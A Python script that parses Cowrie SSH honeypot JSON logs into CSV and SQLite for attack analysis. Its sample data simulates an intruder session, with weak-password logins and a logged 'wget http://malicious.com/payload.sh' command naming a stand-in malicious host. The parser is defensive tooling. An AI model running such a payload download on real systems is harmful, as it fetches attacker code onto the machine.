#!/usr/bin/env python3
"""
Cowrie SSH Honeypot Log Parser
Reads JSON logs line by line and extracts all available fields dynamically.
"""

import json
import pandas as pd
import sqlite3
from datetime import datetime
import logging
from typing import Dict, Any
from pathlib import Path

# Setup logging
logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
logger = logging.getLogger(__name__)


class CowrieLogParser:
    def __init__(self, db_path: str = "cowrie_logs.db"):
        """Initialize the log parser with database connection."""
        self.db_path = db_path
        self.setup_database()

    def setup_database(self):
        """Create SQLite database and tables if they don't exist."""
        try:
            conn = sqlite3.connect(self.db_path)
            cursor = conn.cursor()

            # Create logs table with dynamic schema
            cursor.execute("""
                CREATE TABLE IF NOT EXISTS cowrie_logs (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    timestamp TEXT,
                    eventid TEXT,
                    src_ip TEXT,
                    src_port INTEGER,
                    dst_ip TEXT,
                    dst_port INTEGER,
                    session TEXT,
                    username TEXT,
                    password TEXT,
                    input TEXT,
                    command TEXT,
                    message TEXT,
                    protocol TEXT,
                    filename TEXT,
                    shasum TEXT,
                    url TEXT,
                    raw_log TEXT,
                    parsed_at TEXT DEFAULT CURRENT_TIMESTAMP
                )
            """)

            # Create attacks table for classified attacks
            cursor.execute("""
                CREATE TABLE IF NOT EXISTS classified_attacks (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    log_id INTEGER,
                    attack_type TEXT,
                    confidence REAL,
                    detected_at TEXT DEFAULT CURRENT_TIMESTAMP,
                    FOREIGN KEY (log_id) REFERENCES cowrie_logs (id)
                )
            """)

            conn.commit()
            conn.close()
            logger.info(f"Database initialized: {self.db_path}")

        except Exception as e:
            logger.error(f"Database setup error: {e}")

    def parse_log_file(self, log_path: str) -> pd.DataFrame:
        """Parse Cowrie JSON log file line by line."""
        if not Path(log_path).exists():
            logger.error(f"Log file not found: {log_path}")
            return pd.DataFrame()

        logs = []
        all_fields = set()

        try:
            with open(log_path, 'r', encoding='utf-8') as f:
                for line_num, line in enumerate(f, 1):
                    line = line.strip()
                    if not line:
                        continue

                    try:
                        log_entry = json.loads(line)
                        all_fields.update(log_entry.keys())
                        logs.append(log_entry)

                    except json.JSONDecodeError as e:
                        print(f"⚠️  Invalid JSON at line {line_num}: {e}")
                        continue

            if not logs:
                print("⚠️  No valid log entries found")
                return pd.DataFrame()

            logger.info(f"Parsed {len(logs)} log entries from {log_path}")

            # Create DataFrame with all detected fields
            df = pd.DataFrame(logs)
            print(f"✅ Successfully parsed {len(df)} log entries")

            # Standardize timestamp format
            if 'timestamp' in df.columns:
                df['timestamp'] = pd.to_datetime(df['timestamp'], errors='coerce')

            return df

        except Exception as e:
            print(f"❌ Error parsing log file: {e}")
            return pd.DataFrame()

    def save_to_csv(self, df: pd.DataFrame, output_path: str = "cowrie_dataset.csv"):
        """Save parsed logs to CSV file."""
        try:
            df.to_csv(output_path, index=False)
            logger.info(f"Saved {len(df)} records to {output_path}")
        except Exception as e:
            logger.error(f"Error saving CSV: {e}")

    def save_to_database(self, df: pd.DataFrame):
        """Save parsed logs to SQLite database."""
        if df.empty:
            logger.warning("No data to save to database")
            return

        try:
            conn = sqlite3.connect(self.db_path)

            # Get existing table schema
            cursor = conn.cursor()
            cursor.execute("PRAGMA table_info(cowrie_logs)")
            existing_columns = [row[1] for row in cursor.fetchall()]

            # Add new columns if detected in the data
            df_columns = df.columns.tolist()
            new_columns = [col for col in df_columns if col not in existing_columns and col != 'id']

            for col in new_columns:
                try:
                    cursor.execute(f"ALTER TABLE cowrie_logs ADD COLUMN {col} TEXT")
                    logger.info(f"Added new column: {col}")
                except sqlite3.OperationalError:
                    pass  # Column might already exist

            # Prepare data for insertion
            df_copy = df.copy()

            # Convert timestamps to ISO strings for both raw_log and columns
            if "timestamp" in df_copy.columns:
                df_copy["timestamp"] = pd.to_datetime(
                    df_copy["timestamp"], errors="coerce"
                ).astype(str)

            # Ensure all values are JSON serializable
            df_copy["raw_log"] = df_copy.apply(
                lambda row: json.dumps(row.to_dict(), default=str), axis=1
            )

            # Save to database
	    # Ensure all values are JSON serializable
            for col in df_copy.columns:
               df_copy[col] = df_copy[col].apply(
               lambda x: json.dumps(x) if isinstance(x, (list, dict)) else x
               )

            df_copy.to_sql('cowrie_logs', conn, if_exists='append', index=False)

            conn.commit()
            conn.close()

            logger.info(f"Saved {len(df)} records to database")

        except Exception as e:
            logger.error(f"Database save error: {e}")

    def get_latest_logs(self, limit: int = 100) -> pd.DataFrame:
        """Retrieve latest logs from database."""
        try:
            conn = sqlite3.connect(self.db_path)
            query = f"SELECT * FROM cowrie_logs ORDER BY id DESC LIMIT {limit}"
            df = pd.read_sql_query(query, conn)
            conn.close()
            return df
        except Exception as e:
            logger.error(f"Error retrieving logs: {e}")
            return pd.DataFrame()

    def parse_single_entry(self, log_entry: str) -> Dict[str, Any]:
        """Parse a single log entry from JSON string."""
        try:
            return json.loads(log_entry)
        except json.JSONDecodeError as e:
            logger.error(f"Invalid JSON entry: {e}")
            return {}


def main():
    """Main function for testing the parser."""
    parser = CowrieLogParser()

    # Default log path
    log_path = "/home/honeypot/honeypot/var/log/cowrie/cowrie.json"

    # Check if default path exists, otherwise use sample data
    if not Path(log_path).exists():
        logger.warning(f"Default log path not found: {log_path}")
        logger.info("Creating sample data for testing...")

        # Create sample log entries
        sample_logs = [
            {"timestamp": "2024-01-15T10:30:45.123456Z", "eventid": "cowrie.login.failed", "src_ip": "192.168.1.100", "src_port": 45678, "dst_port": 22, "session": "session1", "username": "root", "password": "123456", "protocol": "ssh"},
            {"timestamp": "2024-01-15T10:31:12.456789Z", "eventid": "cowrie.login.success", "src_ip": "192.168.1.100", "src_port": 45679, "dst_port": 22, "session": "session2", "username": "admin", "password": "admin", "protocol": "ssh"},
            {"timestamp": "2024-01-15T10:31:45.789012Z", "eventid": "cowrie.command.input", "src_ip": "192.168.1.100", "session": "session2", "input": "ls -la", "command": "ls"},
            {"timestamp": "2024-01-15T10:32:15.012345Z", "eventid": "cowrie.command.input", "src_ip": "192.168.1.100", "session": "session2", "input": "wget http://malicious.com/payload.sh", "command": "wget"},
        ]

        # Write sample data
        sample_log_path = "sample_cowrie.json"
        with open(sample_log_path, 'w') as f:
            for log in sample_logs:
                f.write(json.dumps(log) + '\n')

        log_path = sample_log_path

    # Parse logs
    df = parser.parse_log_file(log_path)

    if not df.empty:
        # Save to CSV
        parser.save_to_csv(df)

        # Save to database
        parser.save_to_database(df)

        print(f"\nParsed {len(df)} log entries")
        print(f"Columns found: {list(df.columns)}")
        print("\nSample data:")
        print(df.head())

    else:
        print("No valid log entries found")


if __name__ == "__main__":
    main()
